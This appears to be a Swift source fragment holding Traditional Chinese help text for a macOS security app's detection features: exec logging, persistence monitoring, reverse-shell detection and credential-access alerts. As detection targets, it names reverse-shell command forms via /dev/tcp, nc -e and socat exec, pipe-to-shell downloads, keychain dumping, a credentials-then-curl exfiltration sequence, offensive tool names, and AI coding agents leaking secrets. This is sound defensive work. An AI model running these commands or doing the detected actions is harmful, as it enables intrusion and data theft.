                • 貼上前的檢查與立即寫入的設定:開啟後,也會檢查您複製的內容(只觀察剪貼簿的變更計數,變化時才讀取文字;文字不會被儲存,通知中只顯示規則名稱與開頭幾個字元)。如果可能是危險的指令,會在貼上之前通知,可用通知按鈕「清空剪貼簿」清除。不會自動清除或隔離,因為指令尚未執行。macOS 15.4 以上,App 讀取剪貼簿需要許可;沒有許可時不會讀取,狀態會顯示「未允許檢查剪貼簿」。針對歷史記錄的延遲,可透過選單「把立即寫入歷史記錄的設定加到 ~/.zshrc…」,在您同意後加入 `setopt INC_APPEND_HISTORY`(會顯示要新增的行與檔案,寫入前把 ~/.zshrc 複製為 ~/.zshrc.roamswitch-backup,也可以還原)。
                """,
                recommendation: "若擔心被假錯誤頁面或驗證碼誘騙而執行指令，建議考慮開啟此功能。"
            ),
            LocalizedEntry(
                id: "feat_exec_recorder",
                title: "程序執行記錄（eslogger，僅通知，Pro，預設關閉）",
                summary: "透過 RoamSwitch 的 Endpoint Security 延伸功能（無法使用時改用 Apple 內建的 /usr/bin/eslogger；macOS 13 以上）記錄這台 Mac 上啟動了哪些程式，並在某次啟動符合可疑組合時通知您。它不會阻擋任何執行，也不會切斷網路；記錄只保留在這台 Mac 上。",
                details: """
                • 原理：特權輔助程式解析程序啟動的行（JSON）。行有兩個來源，同一時間只運行其中一個。當 RoamSwitch 的 Endpoint Security 延伸功能（RoamSwitchESClient）已建立並執行其用戶端時（延伸功能已獲核准，且已取得完全取用磁碟），讀取延伸功能寫出的、與 eslogger 相同形式的行；否則把 macOS 內建的 `/usr/bin/eslogger exec fork exit` 當作子程序執行並讀取。每 5 秒檢查一次狀態，並自動切換。兩者都是事後觀察，而不是執行前攔截（執行前攔截是另一項功能）。
                • 開啟檔案的行程記錄（選用，預設關閉，是本記錄的附屬選項）：在通知中顯示讀取過偽造憑證檔案、或寫入過 AI 代理程式設定檔和自動啟動位置的行程（PID、父行程、指令、簽章）。輔助程式會再執行兩個 eslogger，一個用於 `open`，一個用於 `create rename unlink clone copyfile truncate`。eslogger 無法依路徑過濾，`open` 會輸出 Mac 開啟的所有檔案，所以輔助程式只檢查每一行裡有沒有要監看的路徑，把符合的少數幾行交給沙盒中的解析行程，其餘立即丟棄。保留下來的只有涉及被監看檔案的事件，在記憶體中保存約三分鐘，不寫入磁碟，也不會傳送到外部。它會佔用 CPU：`open` 一側在正常使用中的實測約佔一個核心的 5%；建立、重新命名、刪除一側的事件少得多，幾乎不增加負載。輔助程式分別量測兩者的負載，最近五分鐘的平均值持續超過上限時，只會讓超限的那一個依序停止 15 分鐘、1 小時、6 小時。上限是 `open` 一側為一個核心的 12%（可在「行程執行記錄」視窗中變更），另一側為 3%。狀態和量測到的負載顯示在「行程執行記錄」視窗中。「完全取用磁碟」的授權與本記錄相同。無法確定行程時，通知中會寫明原因（關閉、因負載暫停、尚未開始、未執行）。延伸功能執行時，寫入側和 `open` 側分別判斷，各自從延伸功能的用戶端讀取。延伸功能只把您想監視的路徑上的事件傳過來（依名稱尋找的規則，對 `open` 只適用於家目錄、/Volumes、/private/tmp 之下）。上限依延伸功能為這項記錄花費的 CPU 時間來衡量（不含核心端的開銷）。
                • 前提：macOS 13 以上，並在「完全取用磁碟」中允許 RoamSwitch。沒有該權限時，視窗只會顯示「無法使用執行記錄：請在「完全取用磁碟」中允許 RoamSwitch（清單中沒有時，用「+」加入 /Applications/RoamSwitch.app）」（或找不到 eslogger），不會改用持續輪詢。啟用記錄之前、輔助程式啟動之前的事件不會被記錄。使用延伸功能時需要兩樣東西，兩者齊備後才會運作：（1）在系統設定的「一般」→「登入項目與延伸功能」中，於「端點安全性延伸功能」下開啟「RoamSwitchESClient」（需要管理員密碼；只核准的話，仍缺少完全取用磁碟）；（2）在系統設定的「隱私權與安全性」→「完全取用磁碟」清單中開啟「com.tetsuharu.RoamSwitch.ESClient.systemextension」（延伸功能自己的項目，核准後會自動出現在清單中；需要管理員密碼，開啟後約 1 分鐘內開始運作）；使用 eslogger 時，需要允許清單中的 RoamSwitch（App 的項目）。延伸功能無法使用期間透過 eslogger 記錄，視窗中會顯示原因。
                • 關聯規則（僅通知，預設保持安靜，每條規則都有固定 ID 和 MITRE ATT&CK 技術編號）：瀏覽器/Office/郵件 App 直接啟動 Shell 或指令碼直譯器（exec.shell_from_app，T1059）；從 /tmp、/private/var/tmp、/var/folders 下的暫存資料夾、/Users/Shared 或帶隔離屬性的位置執行未簽署/臨時簽署的二進位檔（exec.untrusted_location，T1204.002）；將 curl/wget 傳給 Shell 的 `sh -c` 單行指令，並伴有 IP 直連 URL、base64、eval、關閉 TLS 驗證或瀏覽器作為父程序等加重因素（exec.pipe_to_shell，T1059.004）；`osascript -e` 把 do shell script 與 base64/eval 結合（exec.osascript_obfuscated，T1059.002）；`xattr -d com.apple.quarantine` 之後 15 分鐘內執行該檔案（exec.quarantine_stripped_then_exec，T1553.001）；launchd 從最近 24 小時內寫入的 LaunchAgent/LaunchDaemon 啟動未簽署/臨時簽署的二進位檔（exec.launchd_untrusted_binary，T1543.001/.004）；在非 Shell 且非 Apple 簽署的祖先程序之下執行 `security find-generic-password -w` 或 `dump-keychain`（exec.keychain_access，T1555.001）；osascript 以外的裸直譯器執行內嵌的 `-c`/`-e`/`-Command` 單行程式碼，並將 base64/eval 與下載或類似 exec 的呼叫結合（exec.interpreter_inline_obfuscated，T1059）；設定了 DYLD_INSERT_LIBRARIES 的非 Apple 簽署二進位檔被執行（exec.dyld_insert_libraries，T1574.006）；既非 RoamSwitch 自身也非 Apple 程序執行的 `tmutil deletelocalsnapshots`/`thinlocalsnapshots`（exec.ransomware_recovery_tampering，T1490）；指令列直接指定 RoamSwitch 放置的誘餌憑證檔案（如 ~/.aws/credentials、~/.env.backup，內容中帶有標記；真實檔案不會符合，透過函式庫讀取的情況由蜜罐權杖監視負責）（exec.honeytoken_path，T1552.001）。另有兩條規則針對由腳本或 AI 代理驅動的攻擊工具鏈（例如 HexStrike AI 後端）：一個行程在 30 秒內以 which/type 連續查詢 8 種以上不同的滲透測試工具（exec.offensive_tool_inventory，T1595），以及腳本執行環境或 AI 程式設計代理在 2 分鐘內啟動 3 種以上此類不同工具（exec.offensive_tool_burst，T1595）。人在終端機裡輸入相同的指令不會被標記。在「終端機」裡正常輸入的 `curl | sh` 不會被刻意標記。 寫在 `sh -c` 指令列中，或直接啟動的 nc、ncat、socat 指令列中的反向 Shell（含綁定 Shell）形態也會被標記（exec.reverse_shell_argv，T1059.004）：攜帶 Shell 的 /dev/tcp、/dev/udp 重新導向，把 mkfifo 管線接到 nc、telnet、openssl s_client 或 ssh 的形態，`nc -e <Shell>`，socat 的 exec:<Shell>，以及透過管線交給 Shell 的 openssl s_client。`echo > /dev/tcp/host/22` 這類連接埠探測，以及僅在文字中提到這些指令的內容不會被標記。
                • 服務帳號啟動的 Shell（exec.shell_from_service，T1505.003）：當 Web 伺服器或應用程式服務程序（httpd、nginx、php-fpm、java、tomcat、gunicorn、uwsgi、node 等）以服務帳號（macOS 內建 Apache 的 `_www`、MacPorts 的 `www` 等）直接啟動 Shell（sh、bash、zsh 等），或 python、perl、ruby、node 的 -c / -e 單行指令時發出通知。這是 Web Shell 執行指令時的典型形態。帳號和服務程序兩者都符合才會偵測，因此以自己的帳號執行的開發伺服器、apachectl、brew services 和 cron 不會通知。要新增帳號，請執行 `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.ServiceUsers "名稱,名稱"`，然後重新啟動 App，或先關閉再重新開啟程序執行記錄（設定只是向清單新增，`_www` 不會被移除）。`_mysql`、`_postgres` 等資料庫帳號不在預設範圍內，因為資料庫本身會啟動 Shell（例如 archive_command）。不啟動程式、直接在 Web 伺服器程序內部執行程式碼的 Web Shell 無法偵測到。之後 RoamSwitch 以「偵測設定在 App 之外被變更」向您確認時，請按「使用變更」；在此之前仍使用原來的值。
                • AI 程式設計代理之下向外傳送的資料（exec.agent_sensitive_send 與 exec.agent_sensitive_then_send，T1048）：當 AI 程式設計代理（claude、codex、gemini、opencode、aider、goose、cursor-agent、openclaw、qwen、crush）啟動的傳輸程式傳送了不應離開這台 Mac 的檔案（SSH 與雲端金鑰、.env 檔案、代理自身的登入檔案、瀏覽器資料、Shell 歷史；不含 .env.example、公開金鑰與 .pem 檔案），或引數中帶有疑似機密的值時，發出通知。傳輸程式包括帶內容或上傳的 curl 與 wget、scp、sftp、rsync、rclone、s3cmd、mc、寫入 s3:// 的 aws s3 cp/mv/sync 與 aws s3api put-object、寫入 gs:// 的 gsutil 與 gcloud storage、az storage blob upload、nc、ncat、socat、telnet 與 ftp。傳送檔案為高嚴重度（顯示橫幅）；僅有疑似機密的值為中（只記錄）。第二條規則（中）：同一代理之下的指令讀取了此類檔案，且 5 分鐘內出現傳送，即使傳送指令沒有寫出檔名（cat ~/.aws/credentials 之後 curl -d @-）也會通知。Authorization 標頭不算洩漏，一般的 curl GET 也不算傳送。限制：只能看到代理作為程序啟動的指令。代理自身的檔案讀取、傳給模型提供者的內容、git push、自行開啟 socket 的指令碼執行環境（python -c、node -e）都看不到；拆分或編碼後的引數可能繞過偵測；程序名稱為 node 的代理無法辨識。僅通知，不會隔離網路。
                • 沒有終端機的 ssh 通道（exec.ssh_remote_forward，T1572）：當 ssh 要求遠端（-R、RemoteForward）或動態（-D、DynamicForward）轉送，且該程序沒有終端機（macOS 回報沒有控制終端機）或由 launchd 直接啟動時，以中嚴重度通知(此規則在中嚴重度下也會顯示橫幅;不會觸發 Air-Gap 或連接埠阻斷)。遠端轉送會讓外部的人透過這台 Mac 自己建立的連線，進入這台 Mac 或其後方的網路；只阻擋傳入連線的防火牆看不到它。在終端機中由人輸入的 ssh -R 有終端機，不會通知。本機轉送（-L）不在範圍內。限制：ssh 以外的通道（chisel、frp、ngrok 等），以及只寫在 ~/.ssh/config 中的 RemoteForward（不會出現在命令列中），此規則看不到。從其他機器透過 SSH 登入這台 Mac 的人所要求的 -R，不會在這台 Mac 上啟動程式，因此此規則看不到；連接埠異常防護(Pro)會根據該工作階段程序(sshd-session)開啟的監聽(包括 127.0.0.1 上的)發出通知。
                • AI 代理之下反覆執行同一操作(exec.agent_repeat，T1059；需手動開啟，預設關閉)：當 AI 程式設計代理之下在短時間內多次執行同一類操作時，以中等嚴重度通知。只統計 ssh、sudo 或 doas、存取其他主機的 curl 或 wget、讀取憑證檔案和 git push；同一操作指忽略大小寫、空白和數字後，程式名稱與參數相同(`ssh web01` 與 `ssh web02` 視為同一個)。統計的是同一操作，而不是失敗：不會檢查每次是否成功。開啟方法：`defaults write com.tetsuharu.RoamSwitch RoamSwitch.ExecRule.AgentRepeat -bool true`；次數(3 到 1000，預設 6)為 `RoamSwitch.ExecRule.AgentRepeatCount`，時間視窗秒數(30 到 86400，預設 600)為 `RoamSwitch.ExecRule.AgentRepeatWindowSecs`。然後重新啟動 App，或先關閉再重新開啟程序執行記錄。反覆的測試或建置等一般迴圈不會被統計，但向多台主機部署，或等待遠端工作的迴圈，在數量上屬於同一操作，會發出通知。僅通知，不會進行隔離。之後 RoamSwitch 以「偵測設定在 App 之外被變更」向您確認時，請按「使用變更」；在此之前仍使用原來的值。
                • 非 Apple 的程式冒用 Apple 程式的名稱或簽名識別碼執行(exec.name_masquerade，T1036)：簽名識別碼以 com.apple. 開頭，但既不是 Apple 平台二進位檔，也不是 Apple 自己的團隊簽名；或者名稱與系統處理程序(launchd、WindowServer 等)相同的檔案在系統位置之外執行時通知(未簽名或 ad-hoc 簽名為高，否則為中)。系統資料夾、/Applications、/usr/local 與 /opt/homebrew 中不判定。
                • 相同偵測的重複：同一規則、同一程式、同一父程序的偵測，從第一次起 5 分鐘內不再通知。仍會記錄，並在事件時間軸中加上「（5 分鐘內相同偵測的重複，未通知）」保留。這 5 分鐘內，同一偵測最多保留 20 筆。
                • 通知：一則通知（Pro）加上事件時間軸中的一筆記錄（來源 execRecorder，處置「僅通知」）。通知本身絕不會觸發 Air-Gap 等隔離。
                • 儲存：分段的 JSON Lines，位於 /Library/Application Support/RoamSwitch/exec_log（僅 root 可讀：0700/0600，因為命令列可能包含機密；App、檢視器與 MCP 伺服器只能透過具權限的 Helper 讀取），預設 200 MB·14 天（可變更；磁碟剩餘空間超過 5% 且超過 1 GB 時，最近 72 小時的記錄最多保留到此大小的 4 倍），當機安全的輪替。各分段以雜湊鏈相連，可發現被刪除、編輯或截斷的分段（「驗證雜湊鏈」）；這是竄改偵測，而非竄改防護。不會記錄環境變數，但命令列引數中可能包含敏感資訊。
                • 負載控制：有界佇列，過載時丟棄最舊的行（計數並顯示），指數退避重新啟動，關閉後 eslogger 會被完全停止。
                • exec.offensive_tool_inventory 與 exec.offensive_tool_burst 的攻擊工具名單新增了 chisel、ligolo、ligolo-ng、suo5、stowaway、iox、venom、mimikatz、certipy、rubeus、kerbrute、bloodhound、sharphound、sliver、havoc、godzilla、behinder、antsword、weevely、fscan、gogo、ehole、oneforall、ksubdomain、dnsx、subzy、tlsx、cdncheck 以及 impacket 系列工具。frp、nps、ngrok、ssh 日常也會使用，因此未加入。 exec.offensive_tool_burst 現在也涵蓋可執行檔位於 /Users、/tmp、/private/tmp、/var/folders 等位置的程式（以 Go 或 Rust 撰寫、自行執行這些工具的代理程式）。從終端機、ssh、login 啟動的程式仍不在範圍內。
                • 檢視與匯出：選單 → 惡意軟體防護 →「程序執行記錄…」（搜尋、程序樹、匯出為 JSON Lines）。MCP 工具 `search_exec_events` 和 `get_process_tree`（Pro，唯讀）。 輸出安全：程序路徑、參數與簽章ID可被攻擊者任意構造，因此這些工具會移除控制字元、將每個字串限制在300個字元以內、把已知的金鑰格式與帶有機密名稱的參數值遮蔽為 ****，並在JSON之後附加第二個文字區塊，標明其為不可信的外部資料。搜尋詞（`query`）同樣只與已遮蔽的命令列進行比對（被遮蔽的值無法透過搜尋找到），長度至少為3個字元，且帶搜尋詞的查詢依工作階段限制頻率，因此無法藉由搜尋逐字元探測金鑰。應用程式本身的檢視視窗則會對您自己的日誌進行全文搜尋。
                """,
                recommendation: "如果需要用於事件調查的執行歷程，可以啟用，並請先在「完全取用磁碟」中允許 RoamSwitch。請把通知當作需要在記錄中查證的線索，而不是入侵的證據。"
            ),
            LocalizedEntry(
                id: "feat_persistence_monitor_guard",
                title: "監控新增自動啟動註冊（LaunchAgent / LaunchDaemon）(Pro)",
                summary: "即時監控新的 LaunchAgent / LaunchDaemon 註冊，當有項目直接啟動殼層或指令碼直譯器，或註冊了簽署無效的執行檔時通知您。此外，在 shell 啟動檔等會自動執行的位置出現可疑行時，也會通知。",
                details: """
                • 監控範圍：透過 FSEvents 監控 `~/Library/LaunchAgents`、`/Library/LaunchAgents` 與 `/Library/LaunchDaemons`（去彈跳約 1.5 秒）。
                • 判斷依據：近期的資訊竊取程式常透過合法 Apple 簽署的 `/bin/bash` 或 `/usr/bin/osascript` 執行以 Base64 隱藏的指令碼來達成持久化。由於直譯器本身的簽署有效，任何直接啟動裸直譯器的註冊，無論簽署狀態都會被視為可疑，其指令碼參數也會經由靜態特徵碼檢查。未簽署或簽署無效的執行檔同樣會被標記。Homebrew services 的包裝程式則為例外。
                • 僅偵測：由於未使用 EndpointSecurity 授權，無法阻止 plist 的寫入本身。系統會在寫入後約 1.5 秒內判斷並回報。
                • 另外監看的位置（會自動執行的地方）：shell 啟動檔（`~/.zshrc`, `~/.zshenv`, `~/.zprofile`, `~/.zlogin`, `~/.zlogout`, `~/.bashrc`, `~/.bash_profile`, `~/.bash_login`, `~/.profile`, `~/.bash_logout`, `~/.config/fish/config.fish`, `~/.config/fish/conf.d/*.fish`, `/etc/zshrc`, `/etc/zshenv`, `/etc/zprofile`, `/etc/zlogin`, `/etc/profile`, `/etc/bashrc`）、`~/.ssh/rc` 和 `/etc/ssh/sshrc`、定期指令碼（`/etc/periodic/{daily,weekly,monthly}`、`/usr/local/etc/periodic/*`、`/etc/{daily,weekly,monthly}.local`，僅在存在時）、存放 git 掛鉤的資料夾（`~/.git-templates/hooks`、`~/.config/git/hooks`、家目錄下最多四層的工作副本（最多 400 個）的 `.git/hooks`，以及 `core.hooksPath` 指向的資料夾；只看有執行權限的掛鉤，不看 `*.sample`；Desktop、Documents、Downloads、Library 內不搜尋，已註冊的專案資料夾除外；`.git` 是檔案的子模組和連結的 worktree 會追到真正的 git 目錄（`.git/modules/<名稱>/hooks`，或連結的 worktree 共用的主儲存庫 `.git/hooks`），共用的資料夾只看一次；工作副本超過 400 個時，超出的部分不看，`get_guard_status` 中的 persistenceMonitor 會變成 partial，其 readers 的 `scopeLimited` 為 true）、登入/登出掛鉤（`/Library/Preferences/com.apple.loginwindow.plist` 中的 LoginHook / LogoutHook），以及資料夾動作指令碼（`~/Library/Scripts/Folder Action Scripts` 和 `/Library/Scripts/Folder Action Scripts`；已編譯的 AppleScript 以 osadecompile 讀取，`.scptd` 套件不讀取）。每 5 秒檢查一次；第一次只記錄既有內容，不通知。不涵蓋 `emond`。
                • Python 啟動檔案：也會檢查 Python 每次啟動時自行執行的檔案，即 Python 本身 site 資料夾以及家目錄下虛擬環境（向下尋找 4 層，每分鐘重新尋找一次，不含 Desktop、Documents、Downloads、Library）中的 `.pth` 檔、`sitecustomize.py`、`usercustomize.py`，以及 `.pth` 從同一資料夾匯入的模組。僅當程式碼讀取三種以上憑證存放位置、解碼後直接執行、下載後直接執行或呈反向 shell 形態時才會通知，隱藏字串的程式碼看不到。
                • 判定（上述位置）：只通知形式為反向 Shell、解碼後直接執行、下載後直接執行、或執行暫存資料夾（`/tmp`、`/var/folders` 等）中程式的行。新增一般的行不會通知。shell 啟動檔、`~/.ssh/rc` 和 git 掛鉤由擁有者頻繁編輯，因此原本就有的可疑行不會再次通知，只通知新增的行。登入/登出掛鉤只要被設定就會通知。
                • 預設值：Pro 版預設開啟。可在「惡意軟體防護」→「監控新增自動啟動註冊(LaunchAgent/Daemon) (Pro)」切換。
                """,
                recommendation: "若收到不熟悉的註冊警告，請檢查通知中顯示的 plist 內容，若不認得就刪除。若是剛安裝合法應用程式後出現，通常沒有問題。若是啟動檔等的通知，請檢視通知中顯示的那一行，沒有印象就刪除它。"
            ),
            LocalizedEntry(
                id: "feat_web_worker_crash_guard",
                title: "監視 Web 伺服器工作處理程序的異常終止(Pro)",
                summary: "當 nginx、Apache 或 PHP-FPM 的工作處理程序在短時間內反覆當機時發出通知。主處理程序會重新建立工作處理程序,所以其他監視看不到。",
                details: """
                • 監視對象:nginx、Apache 與 PHP-FPM(Homebrew 與 macOS 內建)的錯誤記錄,以及 nginx 與 PHP-FPM 設定中的 `error_log`。每 5 秒只讀取新增的行。
                • 判斷:5 分鐘內 3 次因當機訊號(SIGSEGV、SIGABRT、SIGBUS、SIGILL、SIGFPE)而終止。SIGKILL 等不計入。
                • 僅通知:每台伺服器每小時最多一次,不會停止或封鎖任何內容。
                • 預設:Pro 下開啟。
                • 狀態:沒有開關,隨應用程式啟動而開始。正在追蹤的記錄檔數量顯示在選單「Web Shell 偵測規則設定…」視窗中。沒有可追蹤的記錄檔時(例如沒有執行 Web 伺服器的 Mac)什麼也不監視,`get_guard_status` 中的 webWorkerCrashWatch 為 off(原因 log_not_found)。通知僅限 Pro 版。
                • 記錄檔輪替：記錄檔被換成另一個檔案、變短或被清空後重新寫入（copytruncate）時，從開頭讀取新內容。即使 copytruncate 之後又寫得比上次的位置更長，也會用開頭 256 位元組的雜湊分辨出來。
                """,
                recommendation: "請用 `grep signal` 檢視錯誤記錄,並在存取記錄中查找同一時間、每次當機之前的請求。同時請確認 nginx、Apache 是否有尚未套用的安全修補。"
            ),
            LocalizedEntry(
                id: "feat_docker_event_guard",
                title: "偵測 Docker 特權容器與 docker.sock 掛載 (Pro，預設關閉)",
                summary: "在容器啟動時，通知您可能導致容器逃逸的高風險 Docker 設定，例如以 `--privileged` 啟動，或掛載了 `/var/run/docker.sock` 的容器。",
                details: """
                • 運作方式：每 20 秒以 `docker ps` 找出僅是新啟動的容器，再以 `docker inspect` 檢查其設定。偵測格式與 Linux 版完全相同，因此兩個平台會標記相同的條件。
                • 僅發出通知：這是高風險的「設定」，並非確認的入侵事件（例如監控代理程式可能刻意以特權模式執行），因此不會自動封鎖任何內容。
                • 預設關閉：大多數使用者並未使用 Docker，因此即使是 Pro 版也預設關閉。
                • 測試方式：「⚠️ Docker 風險偵測模擬（驗證運作）…」可在不接觸 Docker 的情況下檢查通知路徑是否正常。
                • Exegol（滲透測試環境）的容器：因特權等原因被偵測到的容器，如果帶有 `org.exegol.*` 標籤或使用 Exegol 官方映像檔（`registry.exegol.com/exegol`、`nwodtuhs/exegol`），通知中會多一句說明。僅僅是 Exegol 容器本身不會觸發通知（很多人是有意啟動的）。
                • 看不到的內容:開啟時已在執行的容器不會被檢查。每 20 秒檢查一次,所以在兩次檢查之間啟動又結束的容器看不到。docker 沒有回應期間(Docker Desktop 已停止或未安裝)什麼也偵測不到,選單項目會帶有 ⚠️ 與原因。
                """,
                recommendation: "若您在開發時使用 Docker，建議開啟此功能以及早發現容器逃逸風險。"
            ),
            LocalizedEntry(
                id: "feat_reverse_shell_watch",
                title: "反向 Shell 即時偵測 (Pro)",
                summary: "每隔幾秒檢查已登入使用者的 Shell 或直譯器的輸入輸出是否變成了通往外部伺服器的 TCP 連線，並在疑似反向 Shell 時發出通知。僅限 Pro 版，預設開啟。",
                details: """
                • 開啟方式：透過選單列項目「🐚/✅ 持續監看反向 Shell (Pro)」切換。
                • 原理：每 4 秒用 libproc 讀取程序列表以及各程序開啟的檔案描述符。不執行 lsof 等外部指令，也不讀取連線的內容。安裝了 RoamSwitch 網路擴充功能時,擴充功能一發現對外的 TCP 連線,就會立即只檢查持有該連線的處理程序。每 4 秒一次的檢查照常執行,沒有擴充功能時也一樣。
                • 偵測的形式：(1) Shell 或直譯器（sh、bash、zsh、python、perl、ruby、php、node 等）的輸入（0 號）和輸出（1 號）是同一條已建立的對外 TCP 連線（如 `bash -i >& /dev/tcp/H/P 0>&1`，或用 dup2 接管 socket 的 Python 單行指令）。(2) nc、ncat、socat 透過 `-e`、`--exec` 或 `exec:` 把另一個程式接到連線上。(3) 在 nc 旁邊，由同一個父程序啟動了輸入輸出皆為管線的 Shell（使用 `mkfifo` 的迴圈；Mac 內建的 nc 沒有 `-e`，所以會用這種形式）。
                • 監看的對象：預設僅限公開位址。家用區域網路、Tailscale（100.64.0.0/10）和容器不在監看範圍內，以免遠端開發和 ProxyCommand 造成誤報。開啟選單項目「反向 Shell 偵測：也偵測區域網路內的連線對象」（或 `defaults write com.tetsuharu.RoamSwitch RoamSwitch.ReverseShellWatch.IncludePrivateV1 -bool true`）後，這些也會被監看；迴路位址一律不監看。
                • 對外連線的判定：由監聽連接埠接受的連線，或本機連接埠小於 49152 的連線，不視為反向 Shell。
                • 通知條件：只有連續兩次掃描都看到相同狀態才會通知，每個程序只通知一次。同名程式連線到同一對象的通知，每 15 分鐘最多一次。
                • 僅通知：不會自動結束程序，也不會中斷網路。
                • 限制：App 讀取已登入使用者自己的程序，其他帳號（包括 root）的程序由 root 輔助程式讀取。比 App 舊的輔助程式不會被詢問，此時看不到 root 權限的程序。名稱不在清單中的程式不在監看範圍內；連線到私有位址的情況，在上述選單項目關閉時也不在監看範圍內。只寫在腳本檔案裡的反向 Shell，在連線之前看不到。
                • 允許清單：對於認識的程式，可透過選單「將最近的反向 Shell 偵測加入允許清單…」以「名稱@目標」的形式加入。
                • 程序執行記錄器（feat_exec_recorder）的 `exec.reverse_shell_argv` 在程序啟動時偵測指令列中寫出的形式；本功能偵測連線之後的實際狀態。
                • 失去 Pro 授權後會自動關閉。
                """,
                recommendation: "收到通知後，請確認程式路徑和父程序。如果沒有印象，請先結束該程序並中斷網路，再進行調查。"
            ),
            LocalizedEntry(
                id: "feat_network_settings_watch",
                title: "網路設定變化監控（防偽造 DHCP 與 WPAD，Pro）",
                summary: "把所連網路發放的 DNS 伺服器、路由器和代理伺服器自動設定（PAC），與同一網路之前的狀態相比較，有差異就通知。這是偽造 DHCP 伺服器或 WPAD 中間人攻擊的線索。僅限 Pro 版，預設開啟。",
                details: """
                • 開啟方式：透過選單列項目「🌐/✅ 監看網路設定變化 (Pro)」切換。
                • 原理：接收 macOS 系統設定儲存區（SCDynamicStore）的變化，等待幾秒後，讀取有線和 Wi-Fi（en 介面）的 DNS 與路由器。不使用外部指令，也不產生網路通訊。
                • 比較對象：Wi-Fi 以名稱（SSID）區分網路；讀不到名稱時以及有線連線，以路由器的硬體位址區分。第一次見到的網路只會記住，不會通知。
                • 會通知的變化：(1) 該網路上從未見過的 DNS 伺服器（路由器自身的位址、眾所周知的公共 DNS 以及 RoamSwitch 的安全 DNS 除外）。(2) 從未見過的路由器和從未見過的 DNS 伺服器同時出現，這是偽造 DHCP 伺服器發放的形式，通知會建議您在不清楚原因時停止使用該網路。(3) 來自從未見過的主機的代理伺服器自動設定（PAC）。(4)「自動探索代理伺服器」（WPAD）新近被開啟。路由器自身的位址只有在該路由器已知時才會被排除。若路由器本身是新的，並且把自己的位址也當作 DNS 伺服器發放，則視為新路由器加新 DNS 伺服器，顯示同樣的通知。
                • 不會通知的情況：只有路由器變化時僅作記錄（更換很常見，閘道變化由網路歷史和 ARP 監控負責）。VPN、Tailscale 等通道（utun 等）不在讀取範圍內。儲存在服務設定中的 DNS（由本人、設定描述檔或 RoamSwitch 的安全 DNS 設定）不是網路發放的，因此不與網路的歷史比較（見下一條）。DNS-over-HTTPS 描述檔不會出現在這裡。在出現過三個以上路由器的網路（校園或公司等每個地點子網路不同）中，新路由器被視為正常。
                • 已儲存的 DNS：有線或 Wi-Fi 服務的已儲存設定裡出現以前沒有的 DNS 伺服器時（由 `networksetup -setdnsservers` 或系統設定的「網路」面板寫入），會發出一次較弱的通知。路由器本身的位址、迴路位址、廣為人知的公開解析器、RoamSwitch 的安全 DNS，以及該服務以前儲存過的內容不在此列。無法判斷是誰寫入了已儲存的設定，所以你自己改的也會是同樣的通知；在選單中接受後，會記錄為已知。監看開始後的第一次讀取，以及第一次見到的服務，只做記錄。隧道（utun 等）的服務不讀取。
                • 接受：相同內容的通知只發送一次。對於知道原因的變化（例如更換路由器），請在選單中選擇「將網路設定的基準更新為目前狀態…」，把目前狀態記錄為該網路的正確狀態。不會自動接受。
                • 與稽核的關係：稽核項目「代理伺服器自動探索 (WPAD / PAC)」（proxy_autodiscovery）檢查此刻 WPAD 或網路指定的 PAC 是否生效。
                • 僅通知：不會修改設定，也不會封鎖任何內容。
                • 限制：偽造的 DHCP 伺服器本身看不到，只能從結果的差異中找線索。發放與之前相同 DNS 和路由器的偽造伺服器無法發現。macOS 沒有 LLMNR。macOS 有 NetBIOS 名稱服務（netbiosd），但不監看其回應是否被竄改。mDNS（Bonjour）是依設計運作的功能，不作為偵測對象。
                • 失去 Pro 授權後會自動關閉。
                """,
                recommendation: "收到通知後，請確認網路名稱以及顯示的 DNS 伺服器或路由器。如果更換過路由器或電信業者，請接受；如果沒有印象，請停止使用該網路。"
            ),
            LocalizedEntry(
                id: "feat_browser_credential_watch",
                title: "瀏覽器憑證存取監控 (Pro,預設關閉)",
                summary: "當瀏覽器以外的程式讀取瀏覽器儲存的密碼或 Cookie 檔案時通知您。僅限 Pro,預設關閉,只通知。備份程式這類您認識的程式可以設為例外。",
                details: """
                • 開啟方式:選單項目「瀏覽器憑證存取監控 (Pro)」。即使有 Pro,預設也是關閉的。誰開啟了檔案由 Endpoint Security 延伸功能得知;沒有延伸功能時,改為自己監視檔案的變化,事後用 lsof 查找程式,所以有時無法確定是哪個程式。
                • 監視對象:Chrome、Brave、Edge、Vivaldi、Chromium、Arc、Opera 和 Opera GX 的已儲存密碼和 Cookie 檔案(Login Data、Cookies),Firefox 的 logins.json、key4.db、cookies.sqlite,以及只有在 macOS 允許 RoamSwitch 讀取該資料夾時才監視的 Safari Cookies.binarycookies。瀏覽器自己的讀取不通知。
                • 通知內容:寫明儲存位置、程式(完整路徑和 PID)、它的父程序和指令。不認識的程式的讀取,可能是竊取憑證的惡意軟體(MITRE T1539)。只通知,不會切斷網路。
                • 例外(Pro):rsync、restic、Carbon Copy Cloner 這類備份程式依設計就會讀取這些檔案。使用通知上的按鈕,或在選單項目「已停止的瀏覽器憑證通知…」中輸入,即可設為例外。項目是簽章的團隊 ID(該開發者的所有程式,簽章必須有效)或程式路徑(僅該路徑;路徑不帶簽章,所以之後放在同一路徑的其他檔案也會比對成功)。項目沒有期限。清單最多 64 筆,通知上的按鈕每天最多能停止 20 筆。視窗裡的「恢復所有已停止的通知」可以清空清單。
                • 通用工具沒有按鈕:關於 sh、python、curl 這類 shell、直譯器或網路工具的通知不顯示按鈕,因為設為例外會隱藏透過它執行的所有指令碼。這類例外只能在視窗中輸入來新增。
                • 例外存取的處理:不顯示橫幅,也不產生通知歷史項目。它會作為資訊(「由使用者設為例外」)記入安全活動記錄(`get_incident_timeline`,source 為 browserCredentialWatch),不會出現在 `get_browser_credential_watch_status` 的 `recentEvents` 中。監控保持開啟,並算作執行中。
                • MCP:`get_guard_status` 的 `browserCredentialWatchGuard` 項目帶有 `userExclusionCount` 和 `userExclusions`(kind、value、developerName、addedAt、source),唯讀。無法透過 MCP 新增例外。`source` 表示該項目的新增方式(通知上的按鈕或手動輸入)。舊版本儲存的項目沒有此欄位。
                """,
                recommendation: "如果不是您自己安裝的程式,請把通知當作真實情況:查明程式的來源,結束它,並更改該瀏覽器中儲存的密碼。只把您有意安裝的程式(例如備份工具)設為例外。"
            ),
        ]
    }

    // MARK: - Features: audit, monitoring & platform

    private static func featuresZhHantAudit() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_critical_path_fim",
                title: "重要系統檔案竄改監控（Critical Path FIM）(Pro)",
